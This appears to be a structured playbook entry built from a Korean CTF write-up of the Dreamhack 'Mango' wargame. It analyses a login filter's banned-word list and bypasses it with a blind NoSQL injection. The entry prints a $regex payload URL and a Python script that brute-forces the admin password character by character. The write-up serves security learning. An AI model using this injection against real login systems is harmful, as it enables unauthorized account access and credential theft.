# Mango

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-83873BE29A3CBC09`
> Repository: ymiwm/Dreamhack
> Original path: Wargame/Mango/WriteUp.md
> Source: https://github.com/ymiwm/Dreamhack/blob/54e1b655cf143cc3ba5aeb5b8a1887b407ea5a09/Wargame/Mango/WriteUp.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Link (Mango) Environment 1. Code Analysis[1] main.js Hint BAN filter /login / 2. Vulnerability[2] Blind NoSQL Injection 3. Scenario[3] 4. Payload[4] 5. Exploit[5] 6. Conclusion[6]

## Concept

main.js Hint // flag is in db, {'uid': 'admin', 'upw': '<REDACTED_FLAG>'} Flag의 위치를 알려주고 있으며, upw의 형태 및 조건을 알려주고 있다. BAN const BAN = ['admin', 'dh', 'admi']; 이후 filter에 사용될 문자열들로, 개인적으로 이 부분에서도 약간의 힌트가 있었다고 생각하였다. admin뿐만 아니라 admi까지 따로 제시된 것을 보고 정규표현식을 떠올렸다. filter filter = function(data){ const dump = JSON.stringify(data).toLowerCase(); var flag = false; BAN.forEach(function(word){ if(dump.indexOf(word)!=-1) flag = true; }); return flag; } 파라미터로 전달받은 data를 소문자로 변환하고, BAN 배열을 확인하여 해당하는 문자열이 있다면 true를, 아니라면 false를 반환한다. /login app.get('/login', function(req, res) { if(filter(req.query)){ res.send('filter'); return; } const {uid, upw} = req.query; db.collection('user').findOne({ 'uid': uid,

## Objective

Reproduce the documented solution for Mango and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 4. Payload
- 5. Exploit

## Tools

python

## Phases

### analysis: 4. Payload

전달한 값으로 uid는 admin의 m 자리에 임의의 문자 한개가 포함되는 값, upw는 DH{*}에서 D 이후 임의의 문자열이 추가된 값이다. 해당 값을 입력하면 admin이 출력된다.

```bash
/login?uid[$regex]=ad.in&upw[$regex]=D*
```

### exploitation: 5. Exploit

1. exploit.py upw에 포함될 수 있는 문자를 ALPHANUMERIC에 저장한다. 익스플로잇에 성공하면 admin이 출력되기에 SUCCESS에 해당 문자열을 저장한다. flag를 문자열로 정의하고, 이후 Brute Force Attack에 의해 생성되는 문자열을 저장한다. Flag 문자열이 32자임을 알고 있으므로 32번의 문자 대조를 실시한다. ALPHANUMERIC의 문자를 하나씩 upw 파라미터에 넣어 정규표현식에 맞는 질의인지 확인하고 flag에 문자를 추가해준다. 동작이 모두 완료되면 FLAG값을 알 수 있다. 2. index 3. login - guest 4. login - admin(Regular Expression) 5. Execute exploit.py

```python
import requests
import string

HOST = input("Host: ")
ALPHANUMERIC = string.digits + string.ascii_letters
SUCCESS = 'admin'

flag = ''
for i in range(32):
    for ch in ALPHANUMERIC:
        response = requests.get(f'{HOST}/login?uid[$regex]=ad.in&upw[$regex]=D.{{{flag}{ch}')
        if response.text == SUCCESS:
            flag += ch
            break
    print(f'FLAG: <REDACTED_FLAG>}}')
```

## Source

- Repository: `ymiwm/Dreamhack`
- Path: `Wargame/Mango/WriteUp.md`
- Commit: `54e1b655cf143cc3ba5aeb5b8a1887b407ea5a09`
- URL: https://github.com/ymiwm/Dreamhack/blob/54e1b655cf143cc3ba5aeb5b8a1887b407ea5a09/Wargame/Mango/WriteUp.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
